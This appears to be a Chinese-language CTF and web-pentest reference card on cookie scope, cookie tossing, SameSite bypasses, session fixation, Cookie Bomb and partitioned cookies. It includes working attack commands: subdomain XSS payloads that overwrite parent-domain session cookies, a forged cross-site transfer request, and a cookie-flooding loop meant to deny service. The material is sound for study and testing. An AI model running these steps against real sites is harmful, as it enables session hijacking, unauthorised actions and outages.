---
title: Cookie 作用域、Cookie Tossing 与 SameSite 绕过
categories: ["web"]
topics:
  - cookie 作用域与 Domain/Path 覆盖优先级
  - __Host- / __Secure- 前缀与 Public Suffix List
  - document.domain 遗留与子域写入
  - SameSite=Lax/Strict/None 行为矩阵与 schemeful same-site
  - session fixation 与 Cookie Bomb
  - CHIPS 分区 cookie 与 Partitioned
signals:
  - set-cookie
  - cookie tossing
  - samesite
  - __host-
  - session fixation
  - document.domain
  - partitioned
  - cookie bomb
load_when: 题目出现登录态、会话固定、跨站请求被拒、cookie 未按预期携带，或需要评估子域写入/覆盖与 SameSite 保护强度时加载。
---

# Cookie 作用域、Cookie Tossing 与 SameSite 绕过

> **适用版本**: Chrome/Edge 120+（默认 Lax、schemeful same-site 已启用）、Firefox 121+、Safari 17+/26.2+（支持 Partitioned）；RFC 6265 与 draft-ietf-httpbis-rfc6265bis
> **最后更新**: 2026-12-04
> **覆盖**: 作用域判定（Domain / host-only / Path）、子域写入与同名 cookie 覆盖顺序、cookie 前缀、Public Suffix List、document.domain、SameSite 全矩阵与 top-level 例外、Cookie Bomb、CHIPS
> **参考**: OWASP WSTG-SESS-02、MDN Set-Cookie、RFC 6265、rfc6265bis draft、PortSwigger SameSite 绕过

---

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

### 第一信号

- `Set-Cookie: sess=...; Domain=example.com`，作用域比应用主机更宽，任何子域都能写同名 cookie。
- 同站不同子域各自下发同名 cookie，登录后偶发串号、被踢下线或权限错乱。
- 请求携带多份同名 cookie，服务端取到非预期那份（覆盖顺序）。
- 跨站 POST 不带会话 cookie，换成 GET 顶层导航就带上（SameSite top-level 例外）。
- cookie 名以 `__Host-` 开头却带 `Domain=` 或 Path 非 `/`，浏览器整条拒收，表现为登录后立刻掉线。
- 前端存在可控 `document.cookie` 写入点，且会话 cookie 缺 `HttpOnly`。
- `Cookie` 请求头体积接近 4KB 或数量接近单域上限，伴随 413/431/400。

### 5 分钟检查清单

```bash
# 1) 登录流程把 Set-Cookie 原样抓下来
curl -sik -c jar.txt -b jar.txt https://app.example.com/login -d 'user=a&pass=b' \
  | grep -i '^set-cookie'

# 2) 每个 cookie 的归属域与 Path
awk 'BEGIN{FS="\t"} !/^#/ {print $6" -> domain="$1" path="$3" secure="$4}' jar.txt
grep -c '^#HttpOnly_' jar.txt

# 3) 子域存活面（决定能否 tossing）
for s in dev test staging admin api cdn static upload; do
  printf '%-8s %s\n' "$s" "$(curl -s -o /dev/null -w '%{http_code}' https://$s.example.com/)"
done

# 4) 子域能否回写父域 cookie
curl -sik "https://dev.example.com/?x=<script>document.cookie='s=1;Domain=example.com;Path=/'</script>" \
  | grep -i '^set-cookie'

# 5) 跨站 POST 是否携带 cookie
curl -sik https://app.example.com/action -X POST -d 'a=1' \
  -H 'Origin: https://evil.test' -o /dev/null -D -
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 子域能写父域 cookie，父站会读 | Domain 过宽，Cookie Tossing / 会话固定可打 |
| 同名 cookie 只有一份生效且非自己写的值 | 覆盖顺序被利用（Path 更长、创建更早者胜） |
| 跨站 GET 导航带 cookie、跨站 POST 不带 | SameSite=Lax（或 Chromium 默认 Lax） |
| 登录后 2 分钟内的跨站 POST 仍带 cookie | Chromium 的 Lax+POST 2 分钟例外 |
| 跨站 XHR 不带 cookie，同站子域请求带 | 比较对象是 site 而非 origin |
| 设了 cookie 但浏览器没存 | 前缀校验失败、`None` 缺 `Secure`、Domain 是 public suffix |
| 首页 431/413，DevTools 显示 Cookie 头巨大 | Cookie Bomb |

---

## 核心知识点

### 作用域三要素与 host-only 语义

响应头原文：`Set-Cookie: SID=abc; Domain=example.com; Path=/; Secure; HttpOnly; SameSite=Lax`。

- **省略 Domain** 生成 host-only cookie：只回传 `app.example.com`，不发往 `dev.example.com`（老版本 IE/Edge 例外会发子域）。
- **声明 Domain** 时做后缀匹配，同时发给 `example.com`、`app.example.com`、`hacker.app.example.com`。
- `Path` 只决定哪些请求携带，不是隔离手段。WSTG 引 RFC 6265 §4.1.2.4：Path「cannot be relied upon for security」——同源其它路径可用 `<iframe>` 加载 cookie 路径下的页面再读 `document.cookie`（非 HttpOnly 时）。
- 作用域只由「域 + 路径」构成，不含端口与协议；`Secure` 是传输限制而非作用域扩展。

### Cookie Tossing 与覆盖顺序

前提：攻击者能在 `example.com` 的**任意子域**执行 JS（子域 XSS、子域接管、可控子域），或控制其响应。子域有权限写 `Domain=example.com` 的 cookie，可向父站「塞」cookie，父站无法区分来源。

同名同域同路径多 cookie 的排序与去重（RFC 6265 §5.4）：Path 更长的排在前面；Path 相同则创建时间更早者在前。服务端框架常取第一个值（PHP `$_COOKIE` 首值），取最后一个则后写入者胜。典型手法是用更具体的 Path（`/admin`）抢占主站 `Path=/` 的位置，或制造同名双 cookie 让后端取值错乱。

会话固定（Session Fixation）是直接把自己的 session id 写进受害者父域 cookie，等受害者登录后该会话获得受害者身份。

### 前缀、PSL 与 document.domain

- `__Secure-`：必须 `Secure` 且来自 HTTPS 页面。
- `__Host-`：必须 `Secure`、**禁止 Domain 属性**、`Path=/`，只能由当前主机写，天然免疫子域 tossing。
- 校验失败时浏览器**整条丢弃**，不降级保存：`Set-Cookie: __Host-SID=1; Domain=example.com` 一定被拒。
- Domain 不允许是 public suffix（`com`、`co.uk`、`github.io`）：`Domain=github.io` 会被拒绝或退化为 host-only，各浏览器行为有差异（**需实测**）。`s3.amazonaws.com` 这类多租户后缀内兄弟租户互写同样被阻断。
- `document.domain` 曾是跨子域同源的开关，实为**降低安全边界**：设置后端口被视作 `null`，且无法再与普通 origin 互访。遗留站点仍暴露它，说明存在跨子域信任假设（能否利用**仅推测**，需实测）。

### SameSite 行为矩阵

| 设置 | 跨站顶层 GET | 跨站顶层 POST | 跨站子资源 / iframe / fetch | 同站（含其它子域） |
| --- | --- | --- | --- | --- |
| `Strict` | 不发送 | 不发送 | 不发送 | 发送 |
| `Lax` | **发送** | 不发送 | 不发送 | 发送 |
| 省略（Chromium） | 发送 | **2 分钟内发送** | 不发送 | 发送 |
| 省略（Firefox/Safari） | 发送 | 发送（受 ETP/ITP 影响） | 受第三方 cookie 策略约束 | 发送 |
| `None` + `Secure` | 发送 | 发送 | 发送 | 发送 |
| `None` 缺 `Secure` | Chromium/Firefox **拒收**，Safari 不强制 | — | — | — |

- SameSite 比较 **site**（scheme + 可注册域）而非 origin：`https://app.example.com` 与 `https://evil.example.com` 同 site，Strict cookie 照发——子域 XSS/子域接管可绕过 SameSite。
- **schemeful same-site**：`http://example.com` 与 `https://example.com` 视为不同 site，混合 scheme 的跨站请求不带 Lax/Strict cookie。
- Lax+POST 例外只对「完全省略 SameSite」的 cookie 生效，显式 `SameSite=Lax` 不享受。
- `Partitioned` 不能替代 SameSite：跨站表单 POST 落在应用自身 top-level 站点时，`SameSite=None; Partitioned` 的 cookie 仍会带上。

### Cookie Bomb 与 CHIPS

- 单 cookie 约 4KB 上限，单域约 180 条，总量约 1 万条；超限时浏览器静默丢弃新 cookie 或驱逐旧 cookie。
- Cookie Bomb：子域向父域写大量超大 cookie 占满配额，使父站新 session cookie 无法写入，或请求头膨胀触发 `431` / `413`、打爆网关 header 缓冲区（nginx `large_client_header_buffers`），造成定向拒绝服务与会话失效。
- CHIPS：`Set-Cookie: __Host-SID=1; Path=/; Secure; HttpOnly; SameSite=None; Partitioned`。以 `{top-level site, host}` 双键分区存储，嵌在 `shop.test` 的 `widget.test` cookie 不会在 `other.test` 嵌入时发送，直接访问 `widget.test` 也不发送。
- 不支持 `Partitioned` 的浏览器忽略该属性按普通 cookie 处理，PoC 结果随浏览器不同。

---

## 攻击链与解题流程

### Step 1 枚举所有 Set-Cookie 与作用域

前提：有登录入口与抓包通道（curl / Burp）。

```bash
for u in / /login /api/me /admin; do
  echo "== $u"; curl -sik "https://app.example.com$u" | grep -i '^set-cookie'
done
```

失败分支：只有 `Set-Cookie` 无 Domain 说明是 host-only，tossing 需另找父域写入点；全部带 `__Host-` 则放弃覆盖路线。

### Step 2 找可控子域

前提：主域有多个子域。

```bash
for s in dev test staging ci api static upload; do
  curl -s -o /dev/null -w "$s %{http_code}\n" "https://$s.example.com/"
done
```

失败分支：全部 404 或无写入能力 → 改用「应用自身开放重定向 + cookie 反射」或「同域上传 SVG/HTML」；仍不行则转 Step 4 只打 SameSite。

### Step 3 Cookie Tossing 覆盖会话

前提：子域可执行 JS 或可返回任意响应。

```bash
# 在子域上下文执行：写父域 cookie，并抢占更具体的 Path
curl -sik "https://dev.example.com/xss?p=<script>document.cookie='SID=attacker;Domain=example.com;Path=/admin'</script>"
```

失败分支：父站用 `__Host-SID` 且严格校验 → 覆盖无效；服务端取最后一个同名值 → 需让受害者重新登录以产生后写入。务必双浏览器交叉验证取值顺序。

### Step 4 判定 SameSite 并找 top-level 例外

前提：已知会话 cookie 的 SameSite 属性。

```bash
curl -sik https://app.example.com/transfer -X POST \
  -H 'Origin: https://evil.test' -H 'Referer: https://evil.test/' \
  --cookie 'SID=<victim>' -d 'to=attacker&amount=1'
```

若攻击路径是**顶层导航**而非子资源，Lax cookie 会带上 → 把 POST 改成 GET，或尝试 method override（`_method=POST`、`X-HTTP-Method-Override`）。若目标是 Chromium 且 cookie 无 SameSite 属性，登录后 2 分钟内的跨站 POST 会带 cookie。

失败分支：显式 `SameSite=Strict` 且 host-only → 只能靠同站子域（Step 2）或 `document.domain` 遗留；都不行则 CSRF 链断。

### Step 5 Cookie Bomb 造成会话失效

前提：子域可写父域 cookie 且无体积限制。

```bash
# 先灌 40 个 ~3.8KB cookie 到父域，再请求父站看会话是否被驱逐 / 是否 431
for i in $(seq 1 40); do
  curl -s -o /dev/null "https://dev.example.com/set?i=$i&v=$(head -c 3800 /dev/zero | tr '\0' A)"
done
curl -sik https://app.example.com/api/me -o /dev/null -D -
```

失败分支：只有浏览器侧变慢而网关无 431/413，说明是本地卡顿不算成果；需确认告警出现在浏览器还是服务器。

### Step 6 验证 CHIPS 与 PSL 边界

前提：目标以第三方嵌入形式存在（iframe / widget）。

```bash
curl -sik "https://widget.example/set" -H 'Sec-Fetch-Site: cross-site' \
  -H 'Origin: https://shop.test' -D - -o /dev/null
curl -sik "https://widget.example/set" -H 'Sec-Fetch-Site: cross-site' \
  -H 'Origin: https://other.test' -D - -o /dev/null
```

失败分支：iframe 内始终缺失且响应无 `Partitioned`，说明被第三方 cookie 策略拦截而非应用缺陷，结论要写清是浏览器默认策略。

---

## 常见变体与绕过

- **Path 抢占**：`Path=/admin`、`Path=/api` 比 `Path=/` 更具体，命中前缀时先取攻击者值。
- **前缀降级**：应用迁移遗留，同时接受 `__Host-SID` 与裸 `SID`，后者可被 tossing。
- **Safari 宽松点**：`SameSite=None` 缺 `Secure` 在 Safari 可能仍被存储（**需实测**，版本敏感）。
- **子域接管**：接管闲置的 `dev.example.com` 获得任意响应能力，无需 XSS。
- **尾点域名**：`example.com.` 与 `example.com` 在部分栈上被判为不同主机，作用域随之变化（**需实测**）。
- **同名多值拼接**：后端把 `Cookie: a=1; a=2` 解析成 `1, 2` 或取首个，可注入第二份实现值偏移。
- **document.domain 放松**：遗留页面设置后，子域脚本可直接读写父域非 HttpOnly cookie。

---

## 工具与脚本模板

### 抓取并汇总作用域（bash）

```bash
#!/usr/bin/env bash
set -u
HOST="${1:-app.example.com}"
tmp=$(mktemp)
curl -sik -c "$tmp" "https://$HOST/" >/dev/null
echo "[*] cookies for $HOST"
awk 'BEGIN{FS="\t"} !/^#/ {printf "%-18s domain=%-22s path=%-10s secure=%s\n", $6,$1,$3,$4}' "$tmp"
echo "[*] httponly: $(grep -c '^#HttpOnly_' "$tmp")"
rm -f "$tmp"
```

### 解析 Set-Cookie 并标注风险（python3）

```python
#!/usr/bin/env python3
import sys

def parse(line):
    parts = [p.strip() for p in line.split(";")]
    name, _, value = parts[0].partition("=")
    attrs = {}
    for p in parts[1:]:
        k, _, v = p.partition("=")
        attrs[k.lower()] = v
    return name.strip(), attrs

for line in sys.stdin:
    if not line.lower().startswith("set-cookie:"):
        continue
    name, a = parse(line.split(":", 1)[1])
    r = []
    if "domain" in a and not name.startswith("__Host-"):
        r.append("父域写入面（tossing 可行）")
    if name.startswith("__Host-") and "domain" in a:
        r.append("前缀违规，将被拒收")
    if "samesite" not in a:
        r.append("依赖浏览器默认（Chromium=Lax，含 2 分钟 POST 例外）")
    if a.get("samesite", "").lower() == "none" and "secure" not in a:
        r.append("None 缺 Secure，Chromium/Firefox 拒收")
    if "httponly" not in a:
        r.append("无 HttpOnly，JS 可读")
    print(f"{name:14s} domain={a.get('domain','<host-only>'):20s} -> {'; '.join(r) or 'ok'}")
```

---

## 易错点与验证

| 现象 | 原因 | 验证方法 |
| --- | --- | --- |
| 子域写了 cookie 但父站读不到 | 写成 host-only（漏 `Domain=`）或 Path 不匹配 | `curl -v` 看父站请求是否带该 cookie；DevTools → Application → Cookies 看 Domain 列 |
| `__Host-` cookie 没生效 | 带 Domain 或 Path 非 `/`，浏览器整条拒收 | 核对四项约束；用裸名做对照（**需实测**） |
| 跨站 POST 失败但 GET 成功 | Lax 只对 top-level 安全方法放行 | 用顶层导航 `location.href=` 替 `<form>`，或换 method override |
| 登录后 2 分钟内 CSRF 成功、之后失败 | Chromium Lax+POST 2 分钟例外 | 计时对照两次请求；显式设 `SameSite=Lax` 后重测 |
| 同站子域请求带 Strict cookie | SameSite 比较 site 而非 origin | 从 `evil.example.com` 页面发请求观察 Cookie 头 |
| cookie 设了但下一次请求没有 | 单域条数/体积超限被驱逐 | DevTools 计数；清空后重测同一请求 |
| 改了 session 但用户没掉线 | 服务端按 name 取首值，新 cookie 排在后面 | 造同名双 cookie，`curl` 分别只发其一比对响应 |
| 分区 cookie 在不同嵌入站点「不工作」 | CHIPS 设计如此，键为 top-level site + host | 同一 top-level 站点重复访问；看 DevTools 的 Partition key 列 |

---

## 进阶方向

1. **覆盖顺序精确建模**：读 RFC 6265 §5.4 排序算法与各框架取值实现（PHP `$_COOKIE` 首值、Node `cookie` 包、Servlet `getCookies` 数组），把「写哪个 Path 抢首位」变成可计算结论。
2. **PSL 边界挖掘**：多租户后缀（`*.github.io`、`*.s3.amazonaws.com`、`*.vercel.app`）内兄弟租户互写，是无子域 XSS 也能 tossing 的常见入口。
3. **CHIPS 与嵌入身份**：评估 `Partitioned` 后嵌入式会话能否被攻击者 top-level 复用，以及无 Partitioned 时第三方 cookie 策略差异带来的假阳性。
4. **与 CSRF / 缓存联动**：tossing 写入的 cookie 若进入服务端缓存键，可升级为跨用户缓存投毒。

---

## 参考来源

- [OWASP WSTG - Cookies Attributes (WSTG-SESS-02)](https://wstg.owasp.org/latest/10-Session_Management/02-Cookies_Attributes/)（访问于 2026-12-04）
- [MDN - Set-Cookie 参考（前缀、SameSite、Partitioned）](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Set-Cookie)（访问于 2026-12-04）
- [MDN - Using HTTP cookies（作用域与创建）](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/Cookies)（访问于 2026-12-04）
- [MDN - Partitioned cookies (CHIPS)](https://developer.mozilla.org/en-US/docs/Web/Privacy/Guides/Third-party_cookies/Partitioned_cookies)（访问于 2026-12-04）
- [RFC 6265 - HTTP State Management Mechanism](https://www.rfc-editor.org/rfc/rfc6265.html)（访问于 2026-12-04）
- [draft-ietf-httpbis-rfc6265bis - Cookie Prefixes](https://datatracker.ietf.org/doc/html/draft-ietf-httpbis-rfc6265bis)（访问于 2026-12-04）
- [PortSwigger - Bypassing SameSite cookie restrictions](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions)（访问于 2026-12-04）
- [Public Suffix List](https://publicsuffix.org/)（访问于 2026-12-04）
- [web.dev - Schemeful Same-Site](https://web.dev/articles/schemeful-samesite)（访问于 2026-12-04）